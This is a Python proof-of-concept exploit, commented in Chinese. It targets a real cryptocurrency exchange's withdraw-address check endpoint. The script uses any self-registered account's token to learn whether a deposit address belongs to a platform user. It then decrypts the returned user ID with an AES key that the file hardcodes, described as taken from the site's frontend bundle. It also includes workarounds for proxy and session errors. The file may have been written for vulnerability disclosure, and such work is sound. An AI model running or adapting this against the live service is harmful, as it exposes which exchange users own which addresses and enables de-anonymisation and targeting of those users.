#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
yubit /mapi 提现地址归属查询 -> 内部 uid 映射 oracle
POST /mapi/cht-asset-withdraw/valid/private/v1/withdraw-address-internal-check
前置: 任意自注册账号的 auth_token（无需 KYC/2FA）+ 目标用户充值地址 + token_config_id
原理: 接口仅校验登录、不校验地址归属；返回 user_id 为 AES-128-ECB(MD5(secret), PKCS7)
      密文，secret 硬编码在公开前端 bundle 中，可离线解密。
"""
import argparse, base64, hashlib, sys, json
import requests

BASE = "https://www.yubit.com"
PATH = "/mapi/cht-asset-withdraw/valid/private/v1/withdraw-address-internal-check"

# 自前端 /user/assets/assets/index-*.js 提取的常量（等同公开）
INTERNAL_USER_ID_SECRET = b"vA7#7J#u&K#^eyZbUtSD3PYmFmbJWz$v"


def decrypt_uid(b64_ct: str) -> str:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import unpad
    key = hashlib.md5(INTERNAL_USER_ID_SECRET).digest()   # AES-128
    pt = AES.new(key, AES.MODE_ECB).decrypt(base64.b64decode(b64_ct))
    return unpad(pt, 16).decode()


def check(session: requests.Session, address: str, config_id: int) -> dict:
    r = session.post(
        BASE + PATH,
        json={"address": address, "token_config_id": config_id},
        headers={
            "platform": "pcweb",
            "Content-Type": "application/json",
            "Connection": "close",       # 规避部分回源节点坏 pod
            "Accept": "application/json",
        },
        timeout=20,
    )
    return r.json()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--token", required=True, help="自注册账号的 auth_token Cookie 值")
    ap.add_argument("--address", required=True, help="待查的充值地址（如 TRC20）")
    ap.add_argument("--config-id", type=int, default=26, help="token_config_id，TRC20=26")
    ap.add_argument("--insecure", action="store_true")
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False                  # 绕过代理，平台代理回源常 502
    s.verify = not a.insecure
    s.cookies.set("auth_token", a.token, domain="www.yubit.com")

    data = check(s, a.address, a.config_id)
    print(json.dumps(data, ensure_ascii=False))

    if data.get("code") == 26200007:
        sys.exit("[!] auth verify fail：该 valid 服务有独立会话态，换另一个账号的 token")
    if data.get("code") != 0:
        sys.exit(f"[!] 非预期返回: {data}")

    d = data.get("data") or {}
    if not d.get("internal_address"):
        print("[-] internal_address=false：该地址不属于本平台用户（这本身就是判定 oracle）")
        return
    ct = d.get("user_id")
    print("[+] internal_address=true")
    print("[+] uid(decrypted) =", decrypt_uid(ct))

    # 自校验：查自己的地址应解出本账号 uid
    # 若与调用者 uid 不同，即为跨用户「地址->账号」映射泄露
    print("[*] 与调用者 uid 比对即可判定是否跨用户泄露（JWT payload 中 user_id 可解出）")


if __name__ == "__main__":
    main()